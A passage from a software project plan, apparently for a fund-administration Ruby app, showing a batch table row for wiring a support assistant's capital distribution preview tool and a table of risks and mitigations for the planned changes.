| 7 | **B9** Assistant wiring | D-G2 preview; plans updated | new `distribution_review/preview.rb`, new `preview_capital_distribution_tool.rb`, `ontology/capital_distribution_review.yml`, `mcp_tool_registry.rb`, `lookup_topics.yml`, `skills/distributions.md`, new `capital_distribution_preview.feature`; docs: `support_assistant_plans/{portfolio,evergreen,fund_performance,distributions}.md` (gaps marked done, answers simplified) | B0, B2, B8 | Low | `SupportAssistantLookups.load_config` loads; preview runner writes nothing, ≤ 25 + one ICP read per commitment | `capital_distribution_preview`, `capital_call_preview`, `mcp_ontology` |

Every batch ends with `bundle exec rubocop <files it wrote>` clean and each item ID present in a code comment.

---

## 13. Risks

| Risk | Where | Mitigation |
|---|---|---|
| A refactor changes a ratio by a paisa | FP-G8, FP-G11, D-G2 | Golden dumps before/after; the batch stops on any difference |
| "Not defined" IRR breaks a screen not in the audit | FP-G3 | Consumer table built from a grep of every `value` reader; render check in the runner; old rows keep 0 until recomputed |
| `valuation_id` fix moves cross-currency figures in company stats and charts | PF-G2 | Count of affected buys printed before shipping; they move to the correct conversion date |
| Nightly recompute load | PF-G3 | Only instruments with a valuation in the window, held buys only, `find_each`, low queue |
| Legacy KYC flips start holding orders | EV-K1 | Visible reason before Confirm; rolls when a next date exists |
| Historic distributions show the totals warning | D-P1 | Legacy rule; warning states facts only |
| Journeys stuck after D-G5 | D-G5 | Check names cause and fix |
| Answer filter removes a legitimate word | S-4 | Exact lists only; replay check reviewed before shipping |
| Template fix flow edges | S-6 | Two scenarios updated; both still refuse safely |
| In-flight work collides | B5a/b, B8, B9 | B0 first; batches list their files |
| Audits growth | D-G1 (small), FP-G1, PF-G1 | Workings not audited; FMV fields excluded from audits |
